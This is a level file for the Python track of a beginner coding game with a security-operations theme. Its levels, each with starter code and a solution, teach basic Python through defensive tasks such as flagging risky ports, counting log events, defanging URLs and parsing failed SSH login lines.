# Python track

Levels for the Python track of Breakpoint. Each level opens with "@@@ level <id>";
scripts/lib/breakpoint-levels.mjs documents the format.

@@@ level py-01
title: Night shift
act: 1
concepts: print(), strings
read: start-here, python-basics

## learn

A **script** is a list of instructions. The computer runs them from top to bottom, one line at a time.

`print()` is the instruction that shows something on the screen. Text goes between quotes, so Python knows it is text and not an instruction.

```python run
print("Good evening.")
print("The kettle is on.")
```

Two `print()` lines give two lines of output. A line that starts with `#` is a **comment**: a note for people, which Python skips.

## brief

You have just joined the night shift at a small security operations centre. Every shift starts the same way: the console prints a banner so the log shows who was watching.

Print these two lines, exactly as shown:

```text
=== BREAKPOINT SOC ===
Shift started. Watching 3 sensors.
```

The first line is already done for you. Press **Run** to see what it prints, then add the second line and press **Check**.

## starter

```python starter
# print() writes one line of text to the terminal.
print("=== BREAKPOINT SOC ===")
```

## solution

```python solution
print("=== BREAKPOINT SOC ===")
print("Shift started. Watching 3 sensors.")
```

## hints

- Each `print()` call writes one line, so the second line needs a second `print()`.
- Text goes inside quotes: `print("like this")`.
- The checker compares character by character: keep the full stop and the capital S.

## debrief

`print()` is how a script reports back. Every tool in this game, from log parsers to scanners, ends by printing something a human (or another program) reads, so getting the exact format right matters.

## check

- case main: Prints the banner

@@@ level py-55
title: Name the host
act: 1
concepts: variables, f-strings
read: python-basics

## learn

A **variable** is a name for a value. Make one with `=`, then use the name wherever you want the value.

To put a variable inside text, write an `f` before the opening quote and the name in curly brackets.

```python run
colour = "red"
count = 4
print(f"I have {count} {colour} pens")
```

Without the `f`, the brackets are printed as they are:

```python run
count = 4
print("I have {count} pens")
```

## brief

The starter code has two variables: the name of a server, and how many alerts it has. Use them to print:

```text
web01 has 3 open alerts
```

Use the variables, not the values. If tomorrow's server is `db02`, only the first line should need to change.

## starter

```python starter
host = "web01"
alerts = 3

# Change this line so it also says how many alerts there are.
print(f"{host}")
```

## solution

```python solution
host = "web01"
alerts = 3

print(f"{host} has {alerts} open alerts")
```

## hints

- Everything goes inside the one pair of quotes: the words, the spaces and both pairs of curly brackets.
- After `{host}`, type ` has `, then `{alerts}`, then the last two words.
- If you see `{alerts}` in the output, the `f` before the quote is missing.

## debrief

Naming a value once and using it many times means there is only one place to change it. Almost every script starts with a few variables like these.

## check

- case main: Prints the sentence
- require /\{\s*alerts\s*\}/: Use the variable with {alerts}, not the number 3.

@@@ level py-63
title: Spot the mistakes
act: 1
concepts: reading errors, fixing typos
read: reading-errors, python-basics

## learn

Every coder makes typing mistakes, every day. When Python cannot follow a line, it stops and tells you why.

```python run fails
drink = "tea"
print(f"One cup of {drnk}")
```

Read it from the bottom up. The last line says what is wrong: there is no variable called `drnk`. The line above says where: line 2.

Python stops at the **first** problem it meets. Fix that one, press Run, and it may show you the next. That is progress, not a new failure.

## brief

This script has **two** small typing mistakes. Fix them so that it prints:

```text
Checking web01
All done
```

Press Run first, and read the message.

## starter

```python starter
server = "web01"
print(f"Checking {sever}")
print("All done"
```

## solution

```python solution
server = "web01"
print(f"Checking {server}")
print("All done")
```

## hints

- The first message is about line 3. Compare it with line 2: how does each one end?
- Every `(` needs a `)` to match.
- The second mistake is on line 2. Compare the name in the curly brackets with the name on line 1.

## debrief

Did you notice that Python complained about line 3 before line 2? It checks that the whole script is written properly before it runs any of it. Spelling mistakes in names only show up once it is running.

## check

- case main: Prints both lines

@@@ level py-56
title: Minutes to seconds
act: 1
concepts: input(), int(), arithmetic
read: python-input

## learn

`input()` reads one line that was typed in, and gives it to you as **text**, even when it looks like a number. `int()` turns that text into a whole number, so you can do sums with it.

```python run stdin="4"
boxes = int(input())
pens = boxes * 12
print(f"{boxes} boxes hold {pens} pens")
```

The sums are `+` add, `-` take away, `*` multiply and `/` divide.

In this game nobody types anything. The level supplies the input, and the **Test input** tab lets you change it.

## brief

A scan reports how long it will take in **minutes**. Read the number, work out how many **seconds** that is, and print it. For an input of `2`:

```text
The scan takes 120 seconds
```

## files

```stdin case=main
2
```

```stdin case=longer
15
```

## starter

```python starter
minutes = int(input())

# Work out the seconds, then print the sentence.
```

## solution

```python solution
minutes = int(input())

seconds = minutes * 60
print(f"The scan takes {seconds} seconds")
```

## hints

- A minute has 60 seconds, so multiply: `minutes * 60`.
- Keep the answer in a variable of its own: `seconds = minutes * 60`.
- Then use it in an f-string: `print(f"The scan takes {seconds} seconds")`.

## debrief

Forgetting `int()` is a mistake everyone makes. `"2" * 60` does not give 120: it repeats the text, and prints sixty 2s in a row.

## check

- case main: 2 minutes
- case longer: 15 minutes

@@@ level py-64
title: Space left
act: 1
concepts: input(), int(), subtraction
read: python-input

## learn

Each `input()` reads the **next** line. For two numbers, use it twice, and give each number its own name.

```python run stdin="20,6"
seats = int(input())
taken = int(input())

free = seats - taken
print(f"{free} seats free")
```

The first `input()` got `20`, and the second got `6`.

## brief

The input has two numbers: the size of a disk in GB, then how much of it is used. Print how much is **left**. For `500` and then `380`:

```text
120 GB free
```

## files

```stdin case=main
500
380
```

```stdin case=full
250
250
```

## starter

```python starter
size = int(input())
used = int(input())

# Work out how much is left, then print it.
print(f"{size} GB free")
```

## solution

```python solution
size = int(input())
used = int(input())

free = size - used
print(f"{free} GB free")
```

## hints

- Take the used space away from the size: `size - used`.
- Put the answer in a variable: `free = size - used`.
- Then change the name inside the curly brackets to `free`.

## debrief

You could also write the sum straight into the text: `{size - used}`. Giving it a name takes one more line, and makes the script easier to read.

## check

- case main: 500 GB, 380 used
- case full: A full disk

@@@ level py-57
title: Too many
act: 1
concepts: if, else, comparisons
read: python-if

## learn

`if` runs some lines only when something is true. `else` runs other lines when it is not.

```python run stdin="31"
temperature = int(input())

if temperature >= 30:
    print("Too hot")
else:
    print("Fine")
```

Two things to copy exactly:

- the colon `:` at the end of the `if` and `else` lines
- the four spaces at the start of the lines inside. That is how Python knows what belongs to the `if`.

| Compare with | Means |
| --- | --- |
| `==` | equal to (two signs: one `=` makes a variable) |
| `!=` | not equal to |
| `>` and `<` | more than, less than |
| `>=` and `<=` | at least, at most |

## brief

Read the number of failed logins. **Five or more** is worth an alert. For an input of `7`:

```text
ALERT: 7 failed logins
```

For anything lower, such as `2`:

```text
OK: 2 failed logins
```

## files

```stdin case=main
7
```

```stdin case=low
2
```

```stdin case=edge
5
```

## starter

```python starter
failed = int(input())

# If there are 5 or more, print the ALERT line.
# Otherwise, print the OK line.
print(f"ALERT: {failed} failed logins")
```

## solution

```python solution
failed = int(input())

if failed >= 5:
    print(f"ALERT: {failed} failed logins")
else:
    print(f"OK: {failed} failed logins")
```

## hints

- Start with `if failed >= 5:` and put the `print()` you already have under it, moved in by four spaces.
- `else:` goes on its own line, level with the `if`.
- "Five or more" includes 5, so use `>=` and not `>`.

## debrief

A number that decides when to raise an alert is called a **threshold**. Picking it is a balance: too low and people ignore the noise, too high and you miss the attack.

## check

- case main: 7 failures
- case low: 2 failures
- case edge: Exactly 5

@@@ level py-65
title: How bad is it?
act: 1
concepts: if, elif, else
read: python-if

## learn

`if` and `else` give you two choices. For more, add `elif`, which is short for "else if".

```python run stdin="14"
age = int(input())

if age >= 18:
    print("adult ticket")
elif age >= 5:
    print("child ticket")
else:
    print("free")
```

Python tries the tests from top to bottom, and stops at the **first** one that is true. 14 is not 18 or more, so it moves on. It is 5 or more, so it prints "child ticket" and skips the rest.

## brief

Security tools often give a problem a score from 0 to 10. Read the score, and print how serious it is:

- 7 or more: `high`
- 4 or more: `medium`
- anything lower: `low`

For an input of `5`:

```text
medium
```

## files

```stdin case=main
5
```

```stdin case=high
9
```

```stdin case=low
1
```

```stdin case=edge
7
```

## starter

```python starter
score = int(input())

if score >= 7:
    print("high")
# Add an elif for medium here.
else:
    print("low")
```

## solution

```python solution
score = int(input())

if score >= 7:
    print("high")
elif score >= 4:
    print("medium")
else:
    print("low")
```

## hints

- The new part goes between the `if` and the `else`.
- The line is `elif score >= 4:`. Do not forget the colon.
- Under it, moved in by four spaces: `print("medium")`.

## debrief

The order matters. If the test for 4 came first, a score of 9 would pass it and be called medium. Start with the strictest test.

## check

- case main: A score of 5
- case high: A score of 9
- case low: A score of 1
- case edge: Exactly 7

@@@ level py-02
title: Failure rate
act: 1
concepts: input(), int(), f-strings, if/else
read: python-if, python-strings

## learn

You have met everything here except rounding. In an f-string, `:.1f` after the name means "show one decimal place".

```python run
eaten = 2
slices = 3
share = eaten / slices * 100
print(f"{share}")
print(f"{share:.1f}%")
```

To turn two numbers into a percentage, divide the part by the total and multiply by 100.

## brief

The authentication server reports two numbers each hour: how many logins **failed**, then how many were attempted in **total**. The checker types both numbers in, one per line, and your script reads them with `input()`.

Print the failure rate with one decimal place:

```text
Failure rate: 37.5%
```

If there were no logins at all (total is `0`), dividing would crash, so print this instead:

```text
Failure rate: n/a
```

## files

```stdin case=main
27
72
```

```stdin case=third
1
3
```

```stdin case=quiet
0
0
```

## starter

```python starter
failed = int(input())
total = int(input())

# Work out the percentage and print it with one decimal place.
```

## solution

```python solution
failed = int(input())
total = int(input())

if total == 0:
    print("Failure rate: n/a")
else:
    rate = failed / total * 100
    print(f"Failure rate: {rate:.1f}%")
```

## hints

- `input()` always returns text; `int()` turns it into a number you can divide.
- An f-string puts values into text: `f"Rate: {rate}"`.
- A format spec after a colon rounds for you: `{rate:.1f}` gives one decimal place.
- Check `if total == 0:` before you divide.

## debrief

Dividing by a number that can be zero is one of the most common crashes in monitoring scripts: the quiet hour at 4am is exactly when nobody logs in. Guard the edge case before it happens.

## check

- case main: 27 failures out of 72
- case third: 1 failure out of 3
- case quiet: No logins at all

@@@ level py-58
title: Roll call
act: 1
concepts: lists, for loops, len()
read: python-loops

## learn

A **list** holds several values in order, inside square brackets. A **for loop** runs the same lines once for each of them.

```python run
fruits = ["apple", "pear", "plum"]

for fruit in fruits:
    print(f"I like {fruit}")

print(f"{len(fruits)} fruits")
```

The first time round, `fruit` is `"apple"`. The next time it is `"pear"`, and so on. You choose the name.

The lines moved in by four spaces are repeated. The last `print()` is not moved in, so it runs once, after the loop. `len()` counts the items in the list.

Press **Step** to watch a loop go round, one line at a time.

## brief

Print one line for each server in the list, then say how many there were:

```text
Checking web01
Checking db02
Checking mail01
3 servers checked
```

## starter

```python starter
servers = ["web01", "db02", "mail01"]

for server in servers:
    # Print the "Checking" line for this server here.
    print(server)

# After the loop, print how many servers were checked.
```

## solution

```python solution
servers = ["web01", "db02", "mail01"]

for server in servers:
    print(f"Checking {server}")

print(f"{len(servers)} servers checked")
```

## hints

- Inside the loop, `server` is one name from the list: `print(f"Checking {server}")`.
- `len(servers)` is 3. You can use it inside the curly brackets: `{len(servers)}`.
- If the last line prints three times, it is inside the loop. Take away the spaces in front of it.

## debrief

The loop does not care whether the list has three servers or three thousand. That is the point of a script: the boring part takes the same effort either way.

## check

- case main: Three servers
- require /\bfor\b/: Use a for loop, so it would work for a longer list too.

@@@ level py-66
title: On the list?
act: 1
concepts: lists, in, input()
read: python-if, python-loops

## learn

`in` asks whether a list contains something. The answer is true or false, so it fits straight into an `if`.

```python run stdin="plum"
fruits = ["apple", "pear", "plum"]
wanted = input()

if wanted in fruits:
    print(f"Yes, we have {wanted}")
else:
    print(f"Sorry, no {wanted}")
```

There is no `int()` this time, because we are reading a word and not a number.

## brief

Only some people may open the server room. Read a name and check whether it is on the list. For `ben`:

```text
ben may enter
```

For anyone else, such as `zoe`:

```text
zoe is not on the list
```

## files

```stdin case=main
ben
```

```stdin case=stranger
zoe
```

## starter

```python starter
allowed = ["ana", "ben", "cat"]
name = input()

# Check whether the name is in the list.
print(f"{name} may enter")
```

## solution

```python solution
allowed = ["ana", "ben", "cat"]
name = input()

if name in allowed:
    print(f"{name} may enter")
else:
    print(f"{name} is not on the list")
```

## hints

- The test is `if name in allowed:`.
- Move the `print()` you already have under it, with four spaces in front.
- Then add `else:` and the other sentence.

## debrief

This is called an **allow list**: anyone who is not on it is refused. It is safer than listing the people to keep out, because you can never think of them all.

## check

- case main: Somebody on the list
- case stranger: Somebody who is not

@@@ level py-67
title: Running total
act: 1
concepts: for loops, adding up
read: python-loops

## learn

To add up a list, start a total at 0 **before** the loop, and add each number to it **inside** the loop.

```python run
prices = [3, 5, 2]
total = 0

for price in prices:
    total = total + price
    print(f"so far: {total}")

print(f"Total: {total}")
```

`total = total + price` looks odd at first. Python works out the right side, then stores the answer back in `total`. A shorter way to write it is `total += price`.

## brief

The list holds the size of each file that somebody downloaded, in MB. Add them up:

```text
Downloaded 175 MB
```

## starter

```python starter
sizes = [20, 5, 110, 40]
total = 0

for size in sizes:
    # Add this size to the total.
    pass

print(f"Downloaded {total} MB")
```

## solution

```python solution
sizes = [20, 5, 110, 40]
total = 0

for size in sizes:
    total = total + size

print(f"Downloaded {total} MB")
```

## hints

- `pass` means "do nothing". Replace it.
- The new line is `total = total + size`.
- Press **Step** to watch the total grow each time round.

## debrief

Python can do this in one go with `sum(sizes)`. It is still worth knowing the long way, because the same pattern counts things, finds the biggest and much more.

## check

- case main: Four downloads
- forbid /print\([^)]*175/: Work the total out in the loop, so it is right for other lists too.

@@@ level py-68
title: Only the failures
act: 1
concepts: for loops, if inside a loop, in with text
read: python-loops, python-strings

## learn

You can put an `if` inside a loop, to use some items and skip the others. The lines that belong to the `if` move in by another four spaces.

`in` works on text too: it asks whether one piece of text appears anywhere in another.

```python run
meals = ["cheese toast", "apple", "cheese pie"]

for meal in meals:
    if "cheese" in meal:
        print(meal)
```

Nothing is printed for "apple", because the test is not true and there is no `else`.

## brief

The list holds four lines from a log. Print only the lines that contain the word `failed`:

```text
ben login failed
cat login failed
```

## starter

```python starter
lines = [
    "ana login ok",
    "ben login failed",
    "cat login failed",
    "dan login ok",
]

for line in lines:
    # Only print the line if it contains "failed".
    print(line)
```

## solution

```python solution
lines = [
    "ana login ok",
    "ben login failed",
    "cat login failed",
    "dan login ok",
]

for line in lines:
    if "failed" in line:
        print(line)
```

## hints

- The test is `if "failed" in line:`.
- It goes inside the loop, so it needs four spaces in front.
- `print(line)` goes inside the `if`, so it needs eight.

## debrief

Going through lines and keeping the ones that matter is most of what log tools do. Later you will do the same with a real file, and only the first few lines of the script change.

## check

- case main: Four log lines
- require /\bif\b/: Use an if inside the loop.

@@@ level py-59
title: What runs there?
act: 1
concepts: dictionaries, in, square brackets
read: python-dictionaries

## learn

A **dictionary** pairs each **key** with a **value**, like a phone book pairs a name with a number. It uses curly brackets, with a colon between the key and its value.

```python run
prices = {"tea": 2, "coffee": 3}

print(prices["coffee"])

if "juice" in prices:
    print("We sell juice")
else:
    print("No juice here")
```

`prices["coffee"]` looks up the value for that key. If the key is not there, Python stops with a `KeyError`, so check with `in` first.

## brief

A **port** is a numbered door into a computer, and most numbers have a usual service behind them. Read a port number and look it up in `SERVICES`. For `22`:

```text
Port 22 is SSH
```

If the number is not in the dictionary, such as `8081`:

```text
Port 8081 is unknown
```

## files

```stdin case=main
22
```

```stdin case=missing
8081
```

```stdin case=web
443
```

## starter

```python starter
SERVICES = {22: "SSH", 25: "SMTP", 53: "DNS", 80: "HTTP", 443: "HTTPS"}

port = int(input())

# If the port is in SERVICES, print its name.
# Otherwise, print that it is unknown.
```

## solution

```python solution
SERVICES = {22: "SSH", 25: "SMTP", 53: "DNS", 80: "HTTP", 443: "HTTPS"}

port = int(input())

if port in SERVICES:
    print(f"Port {port} is {SERVICES[port]}")
else:
    print(f"Port {port} is unknown")
```

## hints

- `if port in SERVICES:` checks whether the number is one of the keys.
- `SERVICES[port]` gives the name. You can put it straight into an f-string: `{SERVICES[port]}`.
- The keys are numbers, not text, which is why the starter code uses `int()`.

## debrief

Knowing a few ports by heart is useful, but the number is only a hint. Anyone can run any program on any port, and attackers often hide on 443 because it looks normal.

## check

- case main: Port 22
- case missing: A port that is not listed
- case web: Port 443

@@@ level py-03
title: Risky ports
act: 1
concepts: lists, for loops, dictionaries, in
read: python-loops, python-dictionaries

## learn

This level joins up things you know: a list, a loop, a dictionary and a counter. The new part is turning one line of text into a list.

```python run stdin="4,10,7"
line = input()
parts = line.split(",")
print(parts)

big = 0
for part in parts:
    number = int(part)
    if number > 5:
        big = big + 1

print(f"{big} of {len(parts)} are big")
```

`split(",")` cuts the text at each comma. The pieces are still text (see the quotes), so each one needs `int()`.

`big` is a **counter**: it starts at 0 before the loop, and goes up by one when we find what we want. `big += 1` is a shorter way to write the same thing.

## brief

A scan of a new server came back as a single line of comma-separated port numbers. Some services should never be exposed to the internet: the dictionary `RISKY` maps those ports to the service name.

For every risky port, in the order they appear, print a line like `RISKY 23 (Telnet)`. Then print a summary:

```text
RISKY 23 (Telnet)
RISKY 3389 (RDP)
2 of 6 ports are risky
```

## files

```stdin case=main
22,23,80,443,3389,8080
```

```stdin case=clean
22,443
```

```stdin case=spaces
445, 21 ,5900
```

## starter

```python starter
RISKY = {21: "FTP", 23: "Telnet", 445: "SMB", 3389: "RDP", 5900: "VNC"}

line = input()
ports = line.split(",")

risky = 0

for port in ports:
    # 1. Turn port into a number with int().
    # 2. If the number is in RISKY, print its line and add one to risky.
    pass

# 3. After the loop, print the summary.
```

## solution

```python solution
RISKY = {21: "FTP", 23: "Telnet", 445: "SMB", 3389: "RDP", 5900: "VNC"}

line = input()
ports = [int(p) for p in line.split(",")]

risky = 0
for port in ports:
    if port in RISKY:
        print(f"RISKY {port} ({RISKY[port]})")
        risky += 1

print(f"{risky} of {len(ports)} ports are risky")
```

## hints

- `line.split(",")` gives a list of strings such as `"23"`; the dictionary keys are numbers, so convert each one with `int()`.
- `int(" 21 ")` ignores the spaces around a number.
- `port in RISKY` checks whether the port is one of the dictionary's keys, and `RISKY[port]` looks up its name.
- Keep a counter that starts at `0` and goes up by one for each risky port; `len(ports)` gives the total.

## debrief

Telnet, FTP, SMB, RDP and VNC turn up again and again in breach reports because they were left reachable from the internet. Turning a scan into a short, sorted list of "fix these first" is a daily task for an analyst.

## check

- case main: A mixed scan
- case clean: Nothing risky
- case spaces: Spaces around the numbers

@@@ level py-69
title: Tidy the name
act: 1
concepts: .strip(), .lower()
read: python-strings

## learn

People type things in all sorts of ways. To a computer, `Sam`, `SAM` and `sam` are three different names. Tidy text before you compare it.

```python run stdin="  YES "
answer = input()
print(f"[{answer}]")

answer = answer.strip()
print(f"[{answer}]")

answer = answer.lower()
print(f"[{answer}]")
```

`.strip()` removes the spaces from both ends. `.lower()` makes every letter small. Neither changes the original text: they hand you a new copy, so store it with `=`.

## brief

Read a user name, tidy it, then say whether it is the `admin` account. For an input of `Admin` with spaces around it:

```text
admin: yes
```

For `  Ben`:

```text
ben: no
```

The checking is done for you. Write the tidying.

## files

```stdin case=main
  Admin 
```

```stdin case=other
  Ben
```

```stdin case=shout
ADMIN
```

## starter

```python starter
name = input()

# Remove the spaces from both ends, then make the letters small.

if name == "admin":
    print(f"{name}: yes")
else:
    print(f"{name}: no")
```

## solution

```python solution
name = input()

name = name.strip()
name = name.lower()

if name == "admin":
    print(f"{name}: yes")
else:
    print(f"{name}: no")
```

## hints

- The first line is `name = name.strip()`.
- The second is the same, with `.lower()`.
- Do not forget `name =` at the start. Without it, the tidy copy is thrown away.

## debrief

You can join the two together: `name.strip().lower()`. Attackers use odd capitals and spaces on purpose, to slip past checks that forget to tidy first.

## check

- case main: Spaces and a capital
- case other: Another user
- case shout: All capitals

@@@ level py-60
title: Keep count
act: 1
concepts: dictionaries, counting, .items()
read: python-dictionaries

## learn

A dictionary can count things: the key is the thing, and the value is how many times you have seen it.

```python run
counts = {}

for animal in ["cat", "dog", "cat"]:
    if animal in counts:
        counts[animal] = counts[animal] + 1
    else:
        counts[animal] = 1

for animal, count in counts.items():
    print(f"{animal} appears {count} times")
```

The first time we meet an animal it is not in the dictionary yet, so we put it in with a count of 1. After that, we add one.

`.items()` gives each key together with its value, so the second loop has two names.

## brief

The input is one line of event names with spaces between them. Count each one, then print the totals in the order the events first appeared:

```text
login: 3
logout: 1
sudo: 1
```

The reading and the printing are done for you. Write the counting.

## files

```stdin case=main
login login logout sudo login
```

```stdin case=other
sudo sudo reboot
```

## starter

```python starter
events = input().split()
counts = {}

for event in events:
    # If the event is already in counts, add one to it.
    # Otherwise, start it at 1.
    pass

for event, count in counts.items():
    print(f"{event}: {count}")
```

## solution

```python solution
events = input().split()
counts = {}

for event in events:
    if event in counts:
        counts[event] = counts[event] + 1
    else:
        counts[event] = 1

for event, count in counts.items():
    print(f"{event}: {count}")
```

## hints

- `pass` means "do nothing". Replace it with your own lines.
- Start with `if event in counts:`, and under it `counts[event] = counts[event] + 1`.
- The `else:` part is `counts[event] = 1`.

## debrief

`split()` with nothing in the brackets cuts at spaces. Counting is the start of most detective work: once you know what normal looks like, the odd one out stands out.

## check

- case main: Five events
- case other: Different events

@@@ level py-04
title: Tally
act: 1
concepts: sys.stdin, .strip(), continue, .get()
read: python-dictionaries, python-collections

## learn

Two small tools make counting tidier.

`.strip()` removes spaces from both ends of some text. Text with nothing in it counts as false, so `if not word:` means "if it is empty". `continue` skips to the next time round the loop.

`counts.get(word, 0)` looks up a key, but gives you `0` instead of an error when the key is missing.

```python run stdin="tea,  tea,,milk"
import sys

counts = {}
for line in sys.stdin:
    word = line.strip()
    if not word:
        continue
    counts[word] = counts.get(word, 0) + 1

print(counts)
```

`for line in sys.stdin` reads the input one line at a time, however many lines there are. It needs `import sys` at the top.

## brief

The event feed sends one event name per line. Count how often each event appears and print a tally, **most common first**. Events with the same count are listed alphabetically.

```text
login_failed: 4
login_ok: 2
logout: 1
sudo: 1
```

The feed is messy: ignore blank lines and any spaces around a name.

The sorting is written for you. A later level, Triage order, explains how that line works.

## files

```stdin case=main
login_failed
login_ok
login_failed
sudo
login_failed
logout
login_ok
login_failed
```

```stdin case=messy
  sudo

password_change
sudo
   password_change
login_ok

```

## starter

```python starter
import sys

counts = {}
for line in sys.stdin:
    event = line.strip()
    # 1. If event is empty, skip it with continue.
    # 2. Add one to this event's count.

# This goes through the counts, most common first. You do not need to change this line.
for event, count in sorted(counts.items(), key=lambda item: (-item[1], item[0])):
    # 3. Print the event and its count.
    pass
```

## solution

```python solution
import sys

counts = {}
for line in sys.stdin:
    event = line.strip()
    if not event:
        continue
    counts[event] = counts.get(event, 0) + 1

for event, count in sorted(counts.items(), key=lambda item: (-item[1], item[0])):
    print(f"{event}: {count}")
```

## hints

- `if not event: continue` skips empty strings.
- `counts.get(event, 0)` returns the current count, or `0` the first time an event is seen.
- In the last loop, replace `pass` with `print(f"{event}: {count}")`.

## debrief

Counting is the backbone of detection: most alerts start as "this happened more often than usual". `collections.Counter` does the same job in one line, and you will use it soon.

## check

- case main: A busy hour
- case messy: Blank lines and stray spaces

@@@ level py-61
title: Your first function
act: 1
concepts: def, parameters, return
read: python-functions

## learn

A **function** is a set of lines with a name, so you can use them again. `def` makes one. The name in the brackets is a **parameter**: it stands for whatever you hand over when you use the function.

```python run
def double(number):
    return number * 2

answer = double(5)
print(answer)
print(double(21))
```

`return` hands the answer back to the line that asked for it. Nothing is printed until we print it ourselves.

Writing the function does not run it. It runs when it is **called**: `double(5)`.

## brief

Write the function `is_short(password)`. It should return `True` if the password has **fewer than 12** characters, and `False` if not.

You only need to write the function. When you press Run, the game calls it with a few passwords and prints what comes back.

## starter

```python starter
def is_short(password):
    # len(password) is the number of characters.
    # Return True if that is fewer than 12, or False if not.
    return False
```

## solution

```python solution
def is_short(password):
    if len(password) < 12:
        return True
    return False
```

```python tail
for password in ["letmein", "correct horse battery", "elevenchars", "twelve chars"]:
    print(password, "->", is_short(password))
```

## hints

- `len("letmein")` is 7.
- `if len(password) < 12:` and under it `return True`.
- `return` ends the function straight away, so a last line of `return False` only runs when the `if` was not true.

## debrief

A comparison is already `True` or `False`, so `return len(password) < 12` does the same job in one line. Both are fine: use the one you find easier to read.

## check

- case main: Checks four passwords

@@@ level py-05
title: Port classes
act: 1
concepts: functions, return, comparison chains
read: python-functions

## learn

A function can have several `if` lines. `return` ends the function, so as soon as one of them matches, the rest are skipped.

```python run
def size(litres):
    if 0 <= litres <= 1:
        return "small"
    if 2 <= litres <= 5:
        return "medium"
    return "large"

print(size(1))
print(size(3))
print(size(20))
```

`0 <= litres <= 1` reads as "litres is between 0 and 1", and includes both ends.

## brief

Write the function `classify_port(port)`. It receives a whole number and **returns** (rather than prints) one of these strings:

| Range | Return |
| --- | --- |
| 0 to 1023 | `"well-known"` |
| 1024 to 49151 | `"registered"` |
| 49152 to 65535 | `"dynamic"` |
| anything else | `"invalid"` |

The checker calls your function with a list of ports and prints each answer, so you will see its output under yours when you run.

## starter

```python starter
def classify_port(port):
    # Return "well-known", "registered", "dynamic" or "invalid".
    pass
```

## solution

```python solution
def classify_port(port):
    if 0 <= port <= 1023:
        return "well-known"
    if 1024 <= port <= 49151:
        return "registered"
    if 49152 <= port <= 65535:
        return "dynamic"
    return "invalid"
```

```python tail
for port in [22, 443, 1023, 1024, 8080, 49151, 49152, 65535, 0, -1, 65536]:
    print(port, classify_port(port))
```

## hints

- `return` hands a value back to whoever called the function; `pass` returns `None`.
- Python allows chained comparisons: `0 <= port <= 1023`.
- Test the boundaries: 1023, 1024, 49151 and 49152 sit right on the edges.

## debrief

Off-by-one mistakes at range boundaries are a classic source of security bugs: a firewall rule written as `< 1024` instead of `<= 1023` is fine, but `< 1023` quietly leaves a port out. Always test the edges.

## check

- case main: Classifies every port

@@@ level py-70
title: Make it safe
act: 1
concepts: .replace()
read: python-strings

## learn

`.replace()` swaps one piece of text for another, everywhere it appears. Give it the old text, then the new.

```python run
note = "Meet on Monday. Monday at 9."
new_note = note.replace("Monday", "Friday")
print(new_note)
```

## brief

When people share a dangerous web address, they change it so that nobody can click on it by accident. Each `.` becomes `[.]`.

Read an address and print the safe version. For `login.bad.example`:

```text
login[.]bad[.]example
```

## files

```stdin case=main
login.bad.example
```

```stdin case=ip
203.0.113.9
```

## starter

```python starter
address = input()

# Swap each . for [.] and print the result.
print(address)
```

## solution

```python solution
address = input()

safe = address.replace(".", "[.]")
print(safe)
```

## hints

- The old text is `"."` and the new text is `"[.]"`.
- `safe = address.replace(".", "[.]")`.
- Print `safe`, not `address`.

## debrief

This is called **defanging**. You will see it in nearly every security report, often with `http` changed to `hxxp` as well.

## check

- case main: A web address
- case ip: An IP address

@@@ level py-62
title: Take it apart
act: 1
concepts: str.split(), indexes
read: python-strings

## learn

`split()` cuts text at the spaces and gives you a list of the pieces. A number in square brackets picks one out. **Counting starts at 0**, so the first piece is `[0]`.

```python run
line = "Monday 9am Dentist"
words = line.split()

print(words)
print(words[0])
print(words[2])
```

## brief

Each line of a log has a date, a server, an event and a user, with spaces between them:

```text
2025-03-14 web01 login_failed ana
```

Read one line and print it like this:

```text
ana on web01: login_failed
```

## files

```stdin case=main
2025-03-14 web01 login_failed ana
```

```stdin case=other
2025-03-15 db02 sudo deploy
```

## starter

```python starter
line = input()
words = line.split()

# words[0] is the date. Find the user, the server and the event.
print(words)
```

## solution

```python solution
line = input()
words = line.split()

server = words[1]
event = words[2]
user = words[3]
print(f"{user} on {server}: {event}")
```

## hints

- Press Run first. The starter code prints the list, so you can count along it.
- The date is `words[0]`, so the server is `words[1]`.
- Give each piece a name before you print it: `user = words[3]`.

## debrief

Giving the pieces names costs three lines and saves whoever reads the script next from counting along the list. Often that is you, a month later.

## check

- case main: A failed login
- case other: Another line

@@@ level py-06
title: Read the line
act: 1
concepts: str.split(), str.startswith(), tuples, None
read: python-strings

## learn

Sometimes the part you want comes straight after some words that never change. Split on those words, and take the piece after them.

```python run
line = "Order 7: Deliver to Sam at 12 Hill Street"

after = line.split("Deliver to ")[1]
print(after)

name = after.split()[0]
print(name)
```

Check that the words are there first, with `if "Deliver to " not in line:`. Without them there is no second piece, and `[1]` stops the script with an `IndexError`.

A function can hand back two values at once as a **tuple**, written in round brackets: `return (name, street)`. To say "there is no answer", return `None`.

## brief

Each failed SSH login leaves a line like these in `auth.log`:

```text
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 198.51.100.23 port 40022 ssh2
```

Write `parse_failed(line)`. For a failed-password line it returns a tuple `(user, ip)`, such as `("root", "203.0.113.9")`. Note the second form: when the account does not exist, sshd adds `invalid user` before the name. For any other line, return `None`.

## starter

```python starter
def parse_failed(line):
    marker = "Failed password for "
    if marker not in line:
        return None
    rest = line.split(marker)[1]
    # rest is now like "root from 203.0.113.9 port 52144 ssh2"
    # 1. If rest starts with "invalid user ", cut that off.
    # 2. The user is the first word of rest.
    # 3. The IP is the first word after " from ".
    return (rest, "")
```

## solution

```python solution
def parse_failed(line):
    marker = "Failed password for "
    if marker not in line:
        return None
    rest = line.split(marker, 1)[1]
    if rest.startswith("invalid user "):
        rest = rest[len("invalid user "):]
    user = rest.split()[0]
    ip = rest.split(" from ")[1].split()[0]
    return (user, ip)
```

```python tail
lines = [
    "Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2",
    "Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 198.51.100.23 port 40022 ssh2",
    "Mar 14 02:14:00 web01 sshd[2210]: Accepted password for deploy from 10.0.4.12 port 50122 ssh2",
    "Mar 14 02:14:31 web01 sshd[2215]: Failed password for invalid user admin from 192.0.2.44 port 1022 ssh2",
    "Mar 14 02:15:02 web01 CRON[2230]: pam_unix(cron:session): session opened for user root",
]
for line in lines:
    print(parse_failed(line))
```

## hints

- To cut the start off: `if rest.startswith("invalid user "):`, then `rest = rest.replace("invalid user ", "")`.
- The user is the first word: `user = rest.split()[0]`.
- The IP comes after `" from "`: `ip = rest.split(" from ")[1].split()[0]`.
- Finish with `return (user, ip)`.

## debrief

